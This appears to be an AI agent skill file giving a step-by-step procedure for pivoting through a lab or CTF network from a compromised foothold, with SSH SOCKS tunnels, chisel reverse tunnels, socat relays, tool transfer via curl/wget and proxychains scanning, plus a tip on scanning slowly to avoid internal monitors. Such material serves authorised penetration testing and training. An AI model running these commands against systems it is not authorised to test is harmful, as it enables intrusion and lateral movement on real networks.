---
name: network-pivot
description: "Pivoting and tunneling through lab networks: SSH, chisel, socat, proxies."
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos]
metadata:
  hermes:
    tags: [pivoting, tunneling, proxychains, ssh-tunnel]
    related_skills: [infra-pentest, password-attacks]
---

# Network Pivot Skill

## When to Use
- Reaching internal-only services in a lab/CTF network after gaining a foothold on a perimeter host, and routing tooling through that foothold.

## Procedure
1. **Map from the foothold**: check interfaces (`ip a`), routes (`ip r`), ARP cache, and listening sockets (`ss -tlnp`) to find extra subnets. Probe the new subnet with a fast sweep: `nmap -sn` or a parallel ping loop. *Done = new subnet list + alive hosts.*
2. **SSH dynamic tunnel (first choice when you have SSH creds/keys)**: `ssh -D 1080 -N user@host` then `proxychains4 nmap -sT ...` — prefix every tool with proxychains via `/etc/proxychains4.conf` (socks5 127.0.0.1 1080). *Check = internal host reachable through proxy.*
3. **No SSH / can't compile? chisel**: `chisel server -p 8000 --reverse` on attacker, `chisel client <attacker>:8000 R:socks` on target → socks5 on attacker :1080. Static binaries work on minimal boxes.
4. **socat relays** for single ports: `socat TCP-LISTEN:9999,fork TCP:<internal>:<port>` on the foothold exposes one internal service directly — simplest option when only one service matters (e.g. SMB or a DB).
5. **File transfer to the foothold** (for dropping chisel): python http.server + curl/wget from target; verify byte size matches (`md5sum` both ends).
6. **Curl/nc through socks** without proxychains: `curl --socks5-hostname 127.0.0.1:1080 http://internal/`.
7. *Done per step = internal service output visible from attacker side, quoted.*

## Common follow-ups after pivot
- Internal web apps: run `web-exploitation` skill with curl through socks.
- Internal SMB/WinRM: rerun `infra-pentest` service deep-dives through the tunnel.
- Re-run the internal scan SLOWLY (-T2) — internal monitors are less tolerant than perimeter ones in real networks.

## Verification (MANDATORY)
1. Every "service reachable" claim = actual tool output through the tunnel (banner, HTTP response), quoted — a `nmap` "open" from the foothold's own output is not proof you can reach it from the attacker side.
2. Test tunnel stability before long scans: run the same request twice, note latency; unstable tunnels corrupt parallel scans (run nmap with `--min-rate 10 --max-retries 2`).
3. Tag `CONFIRMED` / `REJECTED` with the quoted evidence.

## Pitfalls
- proxychains hard-codes DNS through the tunnel; if internal DNS is absent, add hosts to `/etc/hosts` from foothold's `/etc/hosts` or scan by IP.
- nmap SYN scan (-sS) can't proxy — use -sT through proxychains always.
- Chisel/binary detection: some lab boxes lack internet; plan transfer path BEFORE starting the pivot, not after.
- Nested pivots (foothold → second foothold): chain socks with a second chisel listener on the first foothold; document the chain in notes or you will lose track.

## Handoff
- Internal services reached → back to `infra-pentest` deep-dives through the tunnel.
- Credentials found during pivot → `password-attacks`.
- New internal web apps → `web-exploitation` via socks.
